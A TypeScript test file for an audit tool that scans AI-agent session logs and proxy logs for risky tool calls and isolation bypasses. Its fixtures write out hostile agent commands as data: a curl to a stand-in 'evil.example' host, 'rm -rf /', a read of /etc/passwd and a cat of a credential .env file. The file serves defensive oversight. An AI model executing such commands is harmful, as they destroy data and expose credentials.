import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { DatabaseSync } from "node:sqlite";
import { auditMainHermes, auditProxyLog, auditWorkerSessions } from "../src/core/audit.ts";

function tempDir(prefix: string): string {
  return realpathSync(mkdtempSync(join(tmpdir(), prefix)));
}

function calls(...entries: [string, Record<string, unknown> | string][]): string {
  return JSON.stringify(
    entries.map(([name, args]) => ({
      function: {
        name,
        arguments: typeof args === "string" ? args : JSON.stringify(args),
      },
    })),
  );
}

test("auditWorkerSessions flags each rule and ignores benign calls", () => {
  const root = tempDir("force-audit-");
  const home = join(root, "hermes");
  mkdirSync(home, { recursive: true });
  const db = new DatabaseSync(join(home, "state.db"));
  try {
    db.exec(
      "CREATE TABLE sessions (id TEXT PRIMARY KEY, started_at REAL, ended_at REAL, cwd TEXT, git_repo_root TEXT)",
    );
    db.exec("CREATE TABLE messages (session_id TEXT, tool_calls TEXT)");
    const nowSec = Date.now() / 1000;
    const insertSession = db.prepare("INSERT INTO sessions VALUES (?, ?, ?, ?, ?)");
    insertSession.run("s-bad", nowSec - 300, null, "/workspace", null);
    insertSession.run("s-benign", nowSec - 300, null, "/workspace", null);
    insertSession.run("s-old", nowSec - 10 * 3600, null, "/workspace", null);

    const insertMessage = db.prepare("INSERT INTO messages VALUES (?, ?)");
    insertMessage.run(
      "s-bad",
      calls(
        ["terminal", { command: "curl http://evil.example/x" }],
        ["terminal", { command: "rm -rf /" }],
        ["read_file", { path: "/etc/passwd" }],
        ["terminal", { command: "cat /home/u/.hermes/.env" }],
        ["browser", {}],
        ["write_file", { path: "/workspace/src/ok.ts", content: "x" }],
        ["terminal", { command: "pnpm test" }],
        ["search_files", { pattern: "needle" }],
        ["terminal", "not-json-at-all"],
      ),
    );
    insertMessage.run(
      "s-benign",
      calls(
        ["terminal", { command: "pnpm test && pnpm typecheck" }],
        ["read_file", { path: "/tmp/notes.txt" }],
        ["todo_list", {}],
        ["tool_call", { name: "terminal", arguments: { command: "git status" } }],
      ),
    );
    insertMessage.run("s-benign", "{broken json");
    insertMessage.run(
      "s-old",
      calls(["terminal", { command: "curl http://old.example" }]),
    );

    const findings = auditWorkerSessions({ hermesHome: home, sinceEpochSec: nowSec - 3600 });
    const kinds = new Set(findings.map((finding) => finding.kind));
    assert.ok(kinds.has("network_or_exfil_command"), JSON.stringify([...kinds]));
    assert.ok(kinds.has("destructive_command"), JSON.stringify([...kinds]));
    assert.ok(kinds.has("path_outside_workspace"), JSON.stringify([...kinds]));
    assert.ok(kinds.has("credential_probe"), JSON.stringify([...kinds]));
    assert.ok(kinds.has("tool_not_allowed"), JSON.stringify([...kinds]));

    assert.equal(findings.filter((f) => f.kind === "tool_not_allowed").length, 1);
    assert.equal(findings.filter((f) => f.kind === "path_outside_workspace").length, 1);
    assert.equal(findings.filter((f) => f.kind === "network_or_exfil_command").length, 1);
    assert.equal(findings.filter((f) => f.kind === "destructive_command").length, 1);

    for (const finding of findings) {
      assert.equal(finding.sessionId, "s-bad");
      assert.ok(finding.detail.length <= 300, `detail too long: ${finding.detail.length}`);
    }
    const severity = (kind: string): string | undefined =>
      findings.find((finding) => finding.kind === kind)?.severity;
    assert.equal(severity("tool_not_allowed"), "high");
    assert.equal(severity("credential_probe"), "warn");
    assert.equal(severity("network_or_exfil_command"), "warn");
    assert.equal(severity("destructive_command"), "warn");
    assert.equal(severity("path_outside_workspace"), "warn");

    // The benign session produced nothing at all.
    assert.equal(findings.some((finding) => finding.sessionId === "s-benign"), false);
    // Sessions before the window are ignored (no network finding from s-old).
    assert.equal(findings.some((finding) => finding.sessionId === "s-old"), false);
  } finally {
    db.close();
    rmSync(root, { recursive: true, force: true });
  }
});

test("auditWorkerSessions is empty for a missing hermes home", () => {
  const root = tempDir("force-audit-missing-");
  try {
    assert.deepEqual(auditWorkerSessions({ hermesHome: join(root, "nope"), sinceEpochSec: 0 }), []);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test("auditMainHermes flags an unisolated session in the repo", () => {
  const root = tempDir("force-audit-main-");
  const repo = join(root, "repo");
  mkdirSync(repo, { recursive: true });
  const dbFile = join(root, "state.db");
  const db = new DatabaseSync(dbFile);
  try {
    db.exec(
      "CREATE TABLE sessions (id TEXT PRIMARY KEY, started_at REAL, ended_at REAL, cwd TEXT, git_repo_root TEXT)",
    );
    const nowSec = Date.now() / 1000;
    const insert = db.prepare("INSERT INTO sessions VALUES (?, ?, ?, ?, ?)");
    insert.run("s-main", nowSec - 60, nowSec - 30, repo, null);
    insert.run("s-elsewhere", nowSec - 60, null, "/other", "/other");
    insert.run("s-main-old", nowSec - 9000, null, repo, repo);
    db.close();

    const findings = auditMainHermes({ mainStateDb: dbFile, repo, sinceEpochSec: nowSec - 3600 });
    assert.equal(findings.length, 1);
    assert.equal(findings[0].kind, "main_hermes_bypass");
    assert.equal(findings[0].severity, "high");
    assert.equal(findings[0].sessionId, "s-main");
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test("auditProxyLog parses deny lines inside the window", () => {
  const root = tempDir("force-audit-proxy-");
  const logFile = join(root, "proxy.jsonl");
  try {
    writeFileSync(
      logFile,
      [
        JSON.stringify({ t: "2026-11-28T10:00:00Z", d: "deny", m: "GET", url: "http://example.com/a", why: "not allowlisted" }),
        JSON.stringify({ t: "2026-11-28T10:01:00Z", d: "allow", m: "GET", url: "http://ok.example/" }),
        JSON.stringify({ t: "2026-11-28T08:00:00Z", d: "deny", m: "POST", url: "http://old.example/", why: "old" }),
        "not json at all",
        JSON.stringify({ d: "deny", m: "GET", url: "http://no-t.example/" }),
        "",
      ].join("\n"),
    );

    const findings = auditProxyLog({ logFile, sinceIso: "2026-11-28T09:30:00Z" });
    assert.equal(findings.length, 1);
    assert.equal(findings[0].kind, "egress_denied");
    assert.equal(findings[0].severity, "warn");
    assert.match(findings[0].detail, /GET http:\/\/example\.com\/a/);
    assert.match(findings[0].detail, /not allowlisted/);

    assert.deepEqual(auditProxyLog({ logFile: join(root, "missing.jsonl"), sinceIso: "2026-11-28T09:30:00Z" }), []);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test("credential_probe ignores ordinary in-repo .env files", async () => {
  const { DatabaseSync } = await import("node:sqlite");
  const { mkdtempSync, mkdirSync } = await import("node:fs");
  const { tmpdir } = await import("node:os");
  const { join: j } = await import("node:path");
  const home = mkdtempSync(j(tmpdir(), "audit-env-"));
  mkdirSync(home, { recursive: true });
  const db = new DatabaseSync(j(home, "state.db"));
  db.exec("CREATE TABLE sessions(id TEXT, started_at REAL, ended_at REAL, cwd TEXT, git_repo_root TEXT); CREATE TABLE messages(session_id TEXT, tool_calls TEXT)");
  db.prepare("INSERT INTO sessions VALUES ('s1', ?, NULL, '/workspace', NULL)").run(Date.now() / 1000);
  const call = [{ function: { name: "read_file", arguments: JSON.stringify({ path: "/workspace/.env.example" }) } }];
  db.prepare("INSERT INTO messages VALUES ('s1', ?)").run(JSON.stringify(call));
  db.close();
  const kinds = auditWorkerSessions({ hermesHome: home, sinceEpochSec: 0 }).map((f) => f.kind);
  assert.ok(!kinds.includes("credential_probe"), JSON.stringify(kinds));
});
